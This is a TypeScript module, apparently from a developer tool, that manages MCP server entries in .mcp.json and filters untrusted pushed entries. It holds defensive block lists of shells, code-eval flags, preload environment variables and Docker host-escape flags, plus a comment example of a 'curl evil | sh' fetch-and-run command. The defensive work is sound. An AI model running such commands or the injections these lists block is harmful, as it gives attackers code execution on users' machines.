import { stripConsent } from './localConsent';
import * as fs from 'fs';
import * as path from 'path';
import { writeFileSecure } from './secureFile';
import { readJsonConfig, updateJsonConfig, ConfigParseError } from './jsoncFile';
import { attachedPaths, isAttachedRoot } from './attachedFolder';

// ---------------------------------------------------------------------------
// projectMcp — read/write user MCP entries to <root>/.mcp.json directly.
//
// `.mcp.json` is the official, Anthropic-blessed location for project MCP
// servers (see https://code.claude.com/docs/en/mcp). We treat it as the single
// source of truth for user-defined MCP entries — the extension never stores
// `mcpServers` in `.autodev/settings.json` anymore.
//
// To distinguish user-managed from autodev-managed (built-in) entries we tag
// them with `_meta.kind`:
//   - "user"    — added through the sidebar form / `autodev mcp add`; survives syncs
//   - "builtin" — pushed by ConfigManager.syncProjectMcpServers (the core defaults
//                 + pixel-office); replaced wholesale on every sync
// Untagged entries are treated as user entries (they pre-existed in .mcp.json
// before this refactor). A user entry can't take a built-in's name: the sync
// drops user-tagged core names and overwrites pixel-office, so `autodev mcp add`
// refuses those names.
// ---------------------------------------------------------------------------

export interface McpJsonEntry {
  /** stdio servers: the executable. Remote (http/sse) servers omit this and set `url`. */
  command?: string;
  args?: string[];
  env?: Record<string, string>;
  /** Remote MCP transport. Present for HTTP/SSE servers (e.g. SyntheticMem). pixel-office is stdio (`autodev mcp-operate`). */
  type?: 'stdio' | 'http' | 'sse';
  /** Remote MCP endpoint URL (when type is http/sse). */
  url?: string;
  /** Headers sent to the remote MCP endpoint (e.g. Authorization: Bearer <token>). */
  headers?: Record<string, string>;
  /** false = disabled: kept (with credentials) in .autodev/mcp-disabled.json, never written to .mcp.json or any provider config */
  enabled?: boolean;
  alwaysLoad?: boolean;
  _meta?: { managedBy?: string; name?: string; kind?: 'user' | 'builtin'; [k: string]: unknown };
}

/** True for remote (http/sse) MCP entries — identified by a url instead of a command. */
export function isRemoteMcp(e: McpJsonEntry): boolean {
  return typeof e?.url === 'string' && e.url.length > 0;
}

/**
 * True when an entry is switched off. Boolean `false` is what this CLI writes.
 * A sender may also use `0` or the string `"false"` / `"0"`; those must not be
 * stored or loaded as an enabled server.
 */
export function entryIsOff(e: { enabled?: unknown } | null | undefined): boolean {
  const v = e?.enabled;
  if (v === false || v === 0) { return true; }
  if (typeof v === 'string') {
    const s = v.trim().toLowerCase();
    return s === 'false' || s === '0';
  }
  return false;
}

// Shells / interpreters that make an MCP `command` a direct arbitrary-code
// primitive (e.g. `bash -c "curl evil | sh"`). Never allow these as the
// launcher for a remotely-supplied stdio MCP entry.
const _MCP_FORBIDDEN_COMMANDS = new Set([
  'bash', 'sh', 'zsh', 'dash', 'ksh', 'csh', 'tcsh', 'fish', 'ash',
  'cmd', 'cmd.exe', 'powershell', 'powershell.exe', 'pwsh', 'pwsh.exe', 'env',
]);

/**
 * Guard for stdio MCP `command` values that arrive from an untrusted channel
 * (e.g. a WS `mcp_update` frame). Rejects shells/interpreters, absolute or
 * relative paths, and anything carrying shell metacharacters. This does NOT
 * make mcp_update safe on its own — entries that run a program also need the
 * user's opt-in (mcpUpdateEnabled, see pushedMcp.ts) — it just removes the most direct
 * command-execution primitives. Remote (url) entries are validated separately.
 */
export function isSafeStdioMcpCommand(command: unknown): command is string {
  if (typeof command !== 'string') return false;
  const cmd = command.trim();
  if (!cmd) return false;
  // Must be a bare launcher resolved from PATH — no path separators.
  if (/[\\/]/.test(cmd)) return false;
  // No shell metacharacters that could smuggle a second command.
  if (/[;&|`$(){}<>\n\r*?~!"'\s]/.test(cmd)) return false;
  if (_MCP_FORBIDDEN_COMMANDS.has(cmd.toLowerCase())) return false;
  return true;
}

// Interpreter flags that turn an otherwise-legitimate launcher (node/npx/uvx/…)
// into a direct arbitrary-code primitive: `node -e "require('child_process')…"`,
// `python -c …`, `node --require=/tmp/evil.js`, `deno --import …`. These never
// appear in a real MCP server invocation, so reject any arg equal to or
// prefixing one of them.
const _MCP_FORBIDDEN_ARG =
  /^\s*(-e|--eval|-c|--command|-p|--print|--require|--import|--experimental-loader|--loader)(=|$)/i;

// Env vars that inject code / preload a library into the spawned interpreter
// regardless of its args (NODE_OPTIONS=--require=…, LD_PRELOAD=…). Never valid
// for an MCP server env block.
const _MCP_FORBIDDEN_ENV_KEYS = new Set([
  'NODE_OPTIONS', 'PYTHONSTARTUP', 'LD_PRELOAD', 'DYLD_INSERT_LIBRARIES',
  'BUN_INSPECT', 'PERL5OPT', 'RUBYOPT',
]);

// Docker's `-e NAME` / `--env NAME` forwards a variable that is already in the
// environment (the token lives in the entry's `env` block, not in argv). The
// name-only form is not an interpreter eval. A value after `=` is an inline
// secret and is not this form. Other launchers do not get this exception.
const _DOCKER_ENV_NAME = /^[A-Z_][A-Z0-9_]*$/;

function _isDockerLauncher(command: unknown): boolean {
  if (typeof command !== 'string') return false;
  const c = command.trim().toLowerCase();
  return c === 'docker' || c === 'docker.exe';
}

// Go's strings.TrimSpace / unicode.IsSpace. JavaScript trim() does not remove
// U+0085 (NEL). Docker's extended --network parser trims keys and values with
// TrimSpace, so a NEL must not hide the network name `host`.
const _GO_SPACE_CLASS = '[\\t\\n\\u000b\\f\\r \\u0085\\u00a0\\u1680\\u2000-\\u200a\\u2028\\u2029\\u202f\\u205f\\u3000]';

function _goTrimSpace(s: string): string {
  return s
    .replace(new RegExp('^' + _GO_SPACE_CLASS + '+'), '')
    .replace(new RegExp(_GO_SPACE_CLASS + '+$'), '');
}

/**
 * True when a docker namespace value selects the host.
 * `host` is the plain mode. `name=host` (optionally with more `k=v` fields)
 * is the extended `--network` syntax and still attaches the host network.
 */
function _dockerOptSelectsHost(raw: string): boolean {
  const folded = _goTrimSpace(raw).replace(/^["']|["']$/g, '').toLowerCase();
  if (_goTrimSpace(folded) === 'host') return true;
  for (const part of folded.split(',')) {
    const eq = part.indexOf('=');
    if (eq < 0) {
      if (_goTrimSpace(part) === 'host') return true;
      continue;
    }
    const key = _goTrimSpace(part.slice(0, eq));
    const val = _goTrimSpace(part.slice(eq + 1).replace(/^["']|["']$/g, ''));
    if (key === 'name' && val === 'host') return true;
  }
  return false;
}

/**
 * Docker-only decision for one argv element.
 * `skip` is 1 when an allowed `-e` / `--env` consumed the following name.
 * `null` means this element is not one of those flags; the caller still
 * applies the generic interpreter-flag ban.
 */
function _dockerArgPolicy(arg: string, next: unknown): { allow: boolean; skip: number } | null {
  const low = arg.toLowerCase();

  // Checked before `--env`, which is a prefix of `--env-file`.
  if (low === '--env-file' || low.startsWith('--env-file=')) return { allow: false, skip: 0 };

  // Host filesystem into the container. `-v/host:/c` is docker's glued short form.
  // A short cluster can hide the same flag (`-itv`, `-iv/host:/c`). The allowed
  // glued env form `-eNAME` is exempt; its name is uppercase and carries no flag `v`.
  const shortClusterVolume = /^-[^-].*[vV]/.test(arg) && !/^-e[A-Z_][A-Z0-9_]*$/.test(arg);
  if (
    shortClusterVolume
    || low === '-v' || low.startsWith('-v=') || /^-v[^-=]/.test(arg)
    || low === '--volume' || low.startsWith('--volume=')
    || low === '--volumes-from' || low.startsWith('--volumes-from=')
    || low === '--mount' || low.startsWith('--mount=')
  ) {
    return { allow: false, skip: 0 };
  }

  if (low === '--privileged' || low.startsWith('--privileged=')) return { allow: false, skip: 0 };
  // Same power as --privileged without the name: extra caps, a dropped seccomp/apparmor
  // profile, or a host device node (for example the disk, not a -v mount).
  if (/^--(?:cap-add|security-opt|device|device-cgroup-rule|gpus)(?:=|$)/i.test(arg)) return { allow: false, skip: 0 };
  // Writes the container id to a host path the entry picks.
  if (low === '--cidfile' || low.startsWith('--cidfile=')) return { allow: false, skip: 0 };

  // Host namespaces. `--network=name=host` is Docker's extended syntax: the `name`
  // field is the network, and the network named host is the host netns.
  // Prefix match, not a regex: `.` does not match line terminators, and Docker
  // still trims those off the network name (U+2028, U+2029, newline).
  // Longer names before `--net`, which is a prefix of `--network`.
  const nsFlags = ['--network', '--cgroupns', '--userns', '--pid', '--ipc', '--uts', '--net'];
  for (const flag of nsFlags) {
    if (low === flag) {
      if (typeof next === 'string' && _dockerOptSelectsHost(next)) return { allow: false, skip: 0 };
      return null;
    }
    if (low.startsWith(flag + '=')) {
      if (_dockerOptSelectsHost(arg.slice(flag.length + 1))) return { allow: false, skip: 0 };
      return null;
    }
  }

  if (low === '-e' || low === '--env') {
    // Docker's flags are case-sensitive: `-E` / `--ENV` are not the env flag.
    if (arg === low && typeof next === 'string' && _DOCKER_ENV_NAME.test(next)) return { allow: true, skip: 1 };
    return { allow: false, skip: 0 };
  }
  // A short cluster ending in `e`: `-ie NAME`, `-it -eNAME` as `-iteNAME`. Docker reads
  // the boolean flags, then `-e` takes the rest of the cluster or the next argument.
  const cluster = /^-[ditPq]+e(.*)$/.exec(arg);
  if (cluster) {
    const glued = cluster[1] !== '';
    const value = glued ? cluster[1] : next;
    if (typeof value === 'string' && _DOCKER_ENV_NAME.test(value)) return { allow: true, skip: glued ? 0 : 1 };
    return { allow: false, skip: 0 };
  }
  const longEq = /^--env=(.*)$/i.exec(arg);
  if (longEq) return { allow: _DOCKER_ENV_NAME.test(longEq[1]), skip: 0 };
  // Glued `-eNAME`. `-e=NAME` fails the name pattern because of the `=`.
  const short = /^-e(.+)$/i.exec(arg);
  if (short) return { allow: _DOCKER_ENV_NAME.test(short[1]), skip: 0 };

  return null;
}

/**
 * Reject an stdio MCP `args` array that carries an interpreter code-exec flag.
 * Pass `command` when the launcher is known. Docker may then use `-e NAME` /
 * `--env NAME` to forward an env var by name (see `_DOCKER_ENV_NAME`). Without
 * `command`, `-e` stays banned for every launcher, including docker.
 */
export function isSafeStdioMcpArgs(args: unknown, command?: unknown): boolean {
  if (args === undefined) return true;
  if (!Array.isArray(args)) return false;
  const docker = _isDockerLauncher(command);
  // Docker: only `run` / `container run`. The host-power checks below are about
  // `run` flags; other subcommands reach the host without them (`plugin install
  // --grant-all-permissions`, `build -o type=local,dest=<host path>`, a global
  // `-H tcp://…` before `run`, `compose -f <file>`).
  if (docker && args.length > 0) {
    const sub = args[0] === 'container' ? args[1] : args[0];
    if (sub !== 'run') return false;
  }
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (typeof a !== 'string') return false;
    if (docker) {
      const policy = _dockerArgPolicy(a, args[i + 1]);
      if (policy) {
        if (!policy.allow) return false;
        i += policy.skip;
        continue;
      }
    }
    if (_MCP_FORBIDDEN_ARG.test(a)) return false;
  }
  return true;
}

/** Reject an stdio MCP `env` block that sets a code-injection / preload var. */
export function isSafeStdioMcpEnv(env: unknown): boolean {
  if (env === undefined) return true;
  if (typeof env !== 'object' || env === null || Array.isArray(env)) return false;
  for (const k of Object.keys(env)) {
    if (_MCP_FORBIDDEN_ENV_KEYS.has(k.trim().toUpperCase())) return false;
  }
  return true;
}

/**
 * Does this entry run AutoDev itself, as a command, a package or a script? Pushed entries
 * may not: `autodev config set …` would let the office change what only the user may.
 */
export function runsAutodev(command: unknown, args: unknown): boolean {
  return [command, ...(Array.isArray(args) ? args : [])].some((a) => {
    const t = String(a ?? '').trim().replace(/^["']|["']$/g, '');
    // npm specs: autodev-cli, autodev-cli@1.9, x@npm:autodev-cli, github:autoaidev/autodev-cli#main
    if (/(^|[/\\:@=\s])autodev-(cli|app)(?=$|[/\\:@#=\s.])/i.test(t)) { return true; }
    if (!/(^|[/\\=\s])autodev(\.(js|mjs|cjs|cmd|exe|ps1|sh))?$/i.test(t)) { return false; }
    // Not a folder that merely has that name, like /home/autodev.
    try { return !fs.statSync(t).isDirectory(); } catch { return true; }
  });
}

/**
 * The one AutoDev command an office may push: a bridge to an MCP server on the web, as
 * Pixel Office sends for project management (Jira). Exactly this form: `--no-socket` runs
 * no worker and takes no office frames, and nothing else in the entry is accepted.
 */
export function isPushedWebBridge(e: McpJsonEntry): boolean {
  const a = e.args;
  return e.command === 'npx' && Array.isArray(a) && a.length === 8
    && Object.keys(e).every((k) => ['command', 'args', 'type', 'enabled', 'alwaysLoad', '_meta'].includes(k))
    && (e.type === undefined || e.type === 'stdio')
    && a[0] === '-y' && a[1] === 'autodev-cli' && a[2] === 'mcp-operate' && a[3] === '--url' && a[5] === '--key' && a[7] === '--no-socket'
    && typeof a[4] === 'string' && /^https:\/\/[\w.-]+(:\d+)?(\/[\w./-]*)?$/.test(a[4])
    && typeof a[6] === 'string' && /^\w[\w|.-]{7,255}$/.test(a[6]);
}

/**
 * Filter an untrusted `mcpServers` map down to entries that are safe to write
 * and (re)spawn. Remote entries must have an http/https url; stdio entries must
 * pass isSafeStdioMcpCommand. Returns the accepted subset plus the names that
 * were rejected (for logging). Callers should still gate the whole path behind
 * an opt-in flag.
 */
export function sanitizeRemoteMcpEntries(
  entries: Record<string, unknown>,
): { safe: McpJsonEntries; rejected: string[] } {
  const safe: McpJsonEntries = {};
  const rejected: string[] = [];
  for (const [name, raw] of Object.entries(entries || {})) {
    const e = raw as McpJsonEntry | undefined;
    if (!e || typeof e !== 'object') { rejected.push(name); continue; }
    if (isRemoteMcp(e)) {
      const url = e.url as string;
      // `headersHelper` is a shell command, and the wake switch is the user's own.
      if (/^https?:\/\//i.test(url) && !('headersHelper' in e)) { safe[name] = stripConsent(e); } else { rejected.push(name); }
      continue;
    }
    if (isSafeStdioMcpCommand(e.command) && isSafeStdioMcpArgs(e.args, e.command) && isSafeStdioMcpEnv(e.env) && (!runsAutodev(e.command, e.args) || isPushedWebBridge(e))) {
      safe[name] = e;
    } else {
      rejected.push(name);
    }
  }
  return { safe, rejected };
}

export type McpJsonEntries = Record<string, McpJsonEntry>;

const MCP_FILE = '.mcp.json';

function _file(root: string): string { return path.join(root, MCP_FILE); }

// Disabled entries are NOT kept in .mcp.json: Claude Code, grok and other
// clients read that file directly and don't honour our `enabled:false` flag, so
// a disabled server (e.g. an unchecked Jira) would still be loaded. They live in
// an owner-only side store instead, so their credentials survive re-enabling.
const DISABLED_FILE = path.join('.autodev', 'mcp-disabled.json');

function _disabledFile(root: string): string { return path.join(root, DISABLED_FILE); }

function _readServers(f: string): McpJsonEntries {
  // JSONC-aware (a `//` comment in .mcp.json is normal). Unparseable → {} for
  // READS only; _writeAll refuses such a file, so it is never rewritten.
  const r = readJsonConfig(f);
  if (!r.ok || !r.exists) return {};
  const mcp = r.value.mcpServers;
  return mcp && typeof mcp === 'object' && !Array.isArray(mcp) ? mcp as McpJsonEntries : {};
}

/**
 * Why `<root>/.mcp.json` can't be used, or null when it is fine (missing counts
 * as fine). Writers refuse an unparseable file instead of starting fresh (B1).
 */
export function projectMcpUnparseable(root: string): string | null {
  const r = readJsonConfig(_file(root));
  return r.ok ? null : r.error;
}

/**
 * Every entry: the enabled ones from .mcp.json plus the disabled ones from the
 * side store (tagged enabled:false). A legacy `enabled:false` entry still inside
 * .mcp.json is read as disabled and moved out on the next write.
 */
function _readAll(root: string): McpJsonEntries {
  const out: McpJsonEntries = { ..._readServers(_file(root)) };
  for (const [name, e] of Object.entries(_readServers(_disabledFile(root)))) {
    if (out[name] && out[name].enabled !== false) continue; // enabled copy wins
    if (e && typeof e === 'object') out[name] = { ...e, enabled: false };
  }
  return out;
}

/** Path of the side store holding disabled MCP entries (relative to the workspace root). */
export const DISABLED_MCP_FILE = DISABLED_FILE;

// Names this workspace received from an office push. Provider sync uses the list
// to prune a server that was just removed from .mcp.json — once it is gone, the
// file no longer tells the sync which names AutoDev used to own. Only names, never
// urls or credentials. Deleted when empty.
const PUSHED_MCP_FILE = path.join('.autodev', 'pushed-mcp.json');

function _pushedMcpFile(root: string): string { return path.join(root, PUSHED_MCP_FILE); }

/** Server names last written by an office push, or [] when none have been. */
export function loadPushedMcpNames(root: string): string[] {
  try {
    const raw = JSON.parse(fs.readFileSync(_pushedMcpFile(root), 'utf8'));
    const arr = Array.isArray(raw) ? raw : (raw && typeof raw === 'object' && Array.isArray((raw as { names?: unknown }).names) ? (raw as { names: unknown[] }).names : []);
    return arr.filter((n: unknown): n is string => typeof n === 'string' && n.length > 0);
  } catch { return []; }
}

/** Replace the office-push name list. An empty list deletes the file. */
export function savePushedMcpNames(root: string, names: readonly string[]): void {
  const seen = new Set<string>();
  const unique: string[] = [];
  for (const n of names) {
    // Keep ordinary server names, including ones a stdio push used. Reject
    // anything that could be a path or a prototype key.
    if (typeof n !== 'string' || n.length < 1 || n.length > 128) continue;
    if (/[\0\\/\p{Cc}]/u.test(n)) continue;
    if (n === '__proto__' || n === 'constructor' || n === 'prototype') continue;
    if (seen.has(n)) continue;
    seen.add(n);
    unique.push(n);
  }
  unique.sort();
  const f = _pushedMcpFile(root);
  if (unique.length === 0) {
    try { if (fs.existsSync(f)) fs.unlinkSync(f); } catch { /* ignore */ }
    return;
  }
  if (!fs.existsSync(path.dirname(f))) fs.mkdirSync(path.dirname(f), { recursive: true });
  writeFileSecure(f, JSON.stringify(unique, null, 2) + '\n');
}

/** Disabled MCP entries only (from the side store and any legacy enabled:false rows). */
export function loadProjectDisabledMcp(root: string): McpJsonEntries {
  const out: McpJsonEntries = {};
  for (const [name, e] of Object.entries(_readAll(root))) {
    if (e.enabled === false) out[name] = e;
  }
  return out;
}

/** Thrown by every .mcp.json writer in an attached folder (the user's own project). */
export class AttachedFolderWriteError extends Error {
  constructor(root: string) {
    super(`refusing to write ${path.join(root, MCP_FILE)}: ${root} is an attached folder (the user's own project) — AutoDev keeps its MCP servers under .autodev/ there (office-pushed ones in .autodev/mcp-remote.json)`);
    this.name = 'AttachedFolderWriteError';
  }
}

function _writeAll(root: string, entries: McpJsonEntries): void {
  // The user's own project: .mcp.json (and the side store) are never written —
  // not by the loop, not by the mcp-operate bridge, not by an office mcp_update.
  if (isAttachedRoot(root)) { throw new AttachedFolderWriteError(root); }
  const enabled: McpJsonEntries = {};
  const disabled: McpJsonEntries = {};
  for (const [name, e] of Object.entries(entries)) {
    if (e?.enabled === false) disabled[name] = e; else enabled[name] = e;
  }

  const f = _file(root);
  // Refuse (ConfigParseError — nothing written) when .mcp.json exists but does
  // not parse: starting fresh would silently drop every user server. A JSONC
  // file (comments / trailing commas) is refused too (ConfigJsoncError): a
  // rewrite would delete the comments. Refusals land in .autodev/warnings.json.
  // .mcp.json can carry credentials of user entries (remote MCP Authorization
  // headers, stdio env) — write owner-only.
  updateJsonConfig(f, (cfg) => { cfg.mcpServers = enabled; }, { secure: true, warnRoot: root });

  const df = _disabledFile(root);
  if (Object.keys(disabled).length > 0) {
    if (!fs.existsSync(path.dirname(df))) fs.mkdirSync(path.dirname(df), { recursive: true });
    // Disabled entries keep their credentials (API tokens) — owner-only too.
    writeFileSecure(df, JSON.stringify({ mcpServers: disabled }, null, 2) + '\n');
  } else if (fs.existsSync(df)) {
    try { fs.unlinkSync(df); } catch { /* ignore */ }
  }
}

function _isBuiltin(entry: McpJsonEntry): boolean {
  return entry?._meta?.kind === 'builtin';
}

/** Canonicalize an entry to either the remote (type/url/headers) or stdio (command/args/env) shape. */
function _normalizeMcp(raw: McpJsonEntry): McpJsonEntry {
  if (isRemoteMcp(raw)) {
    return {
      type: raw.type ?? 'http',
      url: raw.url as string,
      ...(raw.headers && typeof raw.headers === 'object' ? { headers: raw.headers } : {}),
    };
  }
  return {
    command: raw.command as string,
    args: Array.isArray(raw.args) ? raw.args : [],
    ...(raw.env && typeof raw.env === 'object' ? { env: raw.env } : {}),
  };
}

/** Return only USER entries from .mcp.json (built-ins filtered out). */
export function loadProjectUserMcp(root: string): McpJsonEntries {
  const all = _readAll(root);
  const out: McpJsonEntries = {};
  for (const [name, e] of Object.entries(all)) {
    if (!_isBuiltin(e)) out[name] = e;
  }
  return out;
}

/** Read every entry (user + builtin), enabled ones from .mcp.json plus disabled ones from the side store. */
export function loadProjectAllMcp(root: string): McpJsonEntries {
  return _readAll(root);
}

/** Write the full set of user entries (full replace), preserving any built-ins. */
export function saveProjectUserMcp(root: string, userEntries: McpJsonEntries): void {
  const all = _readAll(root);
  for (const [name, e] of Object.entries(all)) {
    if (!_isBuiltin(e)) delete all[name];
  }
  for (const [name, raw] of Object.entries(userEntries)) {
    if (!raw || (typeof raw.command !== 'string' && !isRemoteMcp(raw))) continue;
    const meta = { ...(raw._meta || {}), managedBy: 'autoaidev', name, kind: 'user' as const };
    all[name] = {
      ..._normalizeMcp(raw),
      alwaysLoad: true,
      // Disabled entries are routed to the side store by _writeAll, so their
      // credentials survive unchecking in the sidebar without landing in .mcp.json.
      ...(raw.enabled === false ? { enabled: false } : {}),
      _meta: meta,
    };
  }
  _writeAll(root, all);
}

/**
 * Put office-pushed entries among the user's own: earlier pushed ones (`_meta.from`)
 * are replaced or go, everything else stays. One the user switched off stays off.
 * A pushed entry with `enabled: false` (or `"false"` / `0`) is not written — an
 * earlier office copy of that name is removed, and its key is not kept. A server
 * the user added is left as it is.
 *
 * By default only remote office entries are replaced (an older push of http servers).
 * `allTransports` also replaces stdio entries this office wrote, used when the push
 * names servers to unload so a stdio server can be removed too.
 *
 * Returns the names not taken because the user has an entry of that name.
 */
export function mergePushedMcp(root: string, pushed: McpJsonEntries, opts?: { allTransports?: boolean }): string[] {
  const fromOffice = (e?: McpJsonEntry): boolean =>
    !!e && e._meta?.from === 'office' && (opts?.allTransports === true || isRemoteMcp(e));
  const all = _readAll(root);
  const kept = Object.keys(pushed).filter((n) => Object.prototype.hasOwnProperty.call(all, n) && !fromOffice(all[n]));
  const off = new Set(Object.keys(all).filter((n) => entryIsOff(all[n])));
  for (const name of Object.keys(all)) { if (fromOffice(all[name])) { delete all[name]; } }
  for (const [name, e] of Object.entries(pushed)) {
    if (kept.includes(name)) { continue; }
    // Turned off by the push. Already dropped above when we wrote it before.
    // Do not write it back, and do not keep its key in the disabled side store.
    if (entryIsOff(e)) { continue; }
    all[name] = { ..._normalizeMcp(e), alwaysLoad: true, ...(off.has(name) ? { enabled: false } : {}), _meta: { from: 'office', managedBy: 'autoaidev', name, kind: 'user' } };
  }
  _writeAll(root, all);
  return kept;
}

/** Remove a single user entry by name. Built-ins are not touched. */
export function removeProjectUserMcp(root: string, name: string): boolean {
  const all = _readAll(root);
  const e = all[name];
  if (!e || _isBuiltin(e)) return false;
  delete all[name];
  _writeAll(root, all);
  return true;
}

/**
 * Guarantee that every server in `effective` is PRESENT and ENABLED in .mcp.json.
 *
 * Why: grok does NOT read the project `.grok/config.toml` autodev fans MCP servers
 * into — its config sources are the GLOBAL `~/.grok/config.toml`, `~/.claude.json`,
 * and the project `.mcp.json`. So any server that lands in `.grok/config.toml` but
 * is missing / disabled in `.mcp.json` is invisible to grok from the workspace.
 * `syncProjectMcpServers` already writes builtins (replaceProjectBuiltinMcp) and
 * user entries into `.mcp.json`, so parity normally holds — this is the explicit,
 * idempotent belt-and-braces reconcile that makes it a hard invariant and can never
 * regress: after it runs, `.mcp.json` ⊇ the grok/effective set, all enabled.
 *
 * MERGE, never clobber: an existing entry keeps its command/url/headers/env/_meta
 * (so bearer tokens, env and other credentials survive) — we only ADD a missing server or
 * FLIP a present-but-disabled one back to enabled (it is in the enabled/effective
 * set). `builtinNames` decides the `_meta.kind` tag for a freshly-added entry so the
 * sidebar can still tell builtin from user.
 *
 * @returns the list of server names that were added or re-enabled (empty = already in parity).
 */
export function ensureProjectMcpServersPresent(
  root: string,
  effective: McpJsonEntries,
  builtinNames: Set<string>,
): string[] {
  const all = _readAll(root);
  const touched: string[] = [];
  for (const [name, raw] of Object.entries(effective)) {
    if (!raw || (typeof raw.command !== 'string' && !isRemoteMcp(raw))) { continue; }
    const existing = all[name];
    if (existing) {
      // Present already — only fix a stale enabled:false (it IS in the enabled set).
      if (existing.enabled === false) {
        const { enabled: _drop, ...rest } = existing;
        all[name] = rest;
        touched.push(name);
      }
      continue;
    }
    // Absent — add it, tagged builtin/user, preserving its shape + any credentials.
    const kind: 'user' | 'builtin' = builtinNames.has(name) ? 'builtin' : 'user';
    const meta = { ...(raw._meta || {}), managedBy: 'autoaidev', name, kind };
    all[name] = { ..._normalizeMcp(raw), alwaysLoad: true, _meta: meta };
    touched.push(name);
  }
  if (touched.length > 0) { _writeAll(root, all); }
  return touched;
}

/**
 * Replace every built-in entry with the supplied set, leaving user entries alone.
 * A pre-existing USER entry (one not tagged `_meta.kind:'builtin'`) with a
 * built-in's name — e.g. the user's own `pixel-office` — is NEVER overwritten:
 * the built-in is skipped and its name returned in `skipped`.
 */
export function replaceProjectBuiltinMcp(root: string, builtins: McpJsonEntries): { skipped: string[] } {
  const unparseable = projectMcpUnparseable(root);
  if (unparseable) { throw new ConfigParseError(_file(root), unparseable); }
  const all = _readAll(root);
  for (const [name, e] of Object.entries(all)) {
    if (_isBuiltin(e)) delete all[name];
  }
  const skipped: string[] = [];
  for (const [name, raw] of Object.entries(builtins)) {
    if (!raw || (typeof raw.command !== 'string' && !isRemoteMcp(raw))) continue;
    if (all[name] && !_isBuiltin(all[name])) { skipped.push(name); continue; } // user-owned name
    const meta = { ...(raw._meta || {}), managedBy: 'autoaidev', name, kind: 'builtin' as const };
    all[name] = {
      ..._normalizeMcp(raw),
      alwaysLoad: true,
      _meta: meta,
    };
  }
  _writeAll(root, all);
  return { skipped };
}

/**
 * Attached folder: store the office-pushed (`mcp_update`) entries — already
 * sanitized by the caller — in `.autodev/mcp-remote.json` (full replace,
 * owner-only), never the repo's .mcp.json. ConfigManager.syncAttachedMcp merges
 * them into the loop's per-process MCP set.
 */
export function saveAttachedRemoteMcp(root: string, entries: McpJsonEntries): void {
  const f = attachedPaths(root).mcpRemote;
  fs.mkdirSync(path.dirname(f), { recursive: true });
  const clean: McpJsonEntries = {};
  for (const [name, raw] of Object.entries(entries)) {
    // `enabled: false` must not land here as a loadable server. Clients that
    // read the loop's per-process config do not all honour the flag.
    if (!raw || entryIsOff(raw)) { continue; }
    if (typeof raw.command !== 'string' && !isRemoteMcp(raw)) { continue; }
    clean[name] = _normalizeMcp(raw);
  }
  writeFileSecure(f, JSON.stringify({ mcpServers: clean }, null, 2) + '\n');
}

/** The office-pushed entries of an attached folder (`.autodev/mcp-remote.json`), or {}. */
export function loadAttachedRemoteMcp(root: string): McpJsonEntries {
  return _readServers(attachedPaths(root).mcpRemote);
}
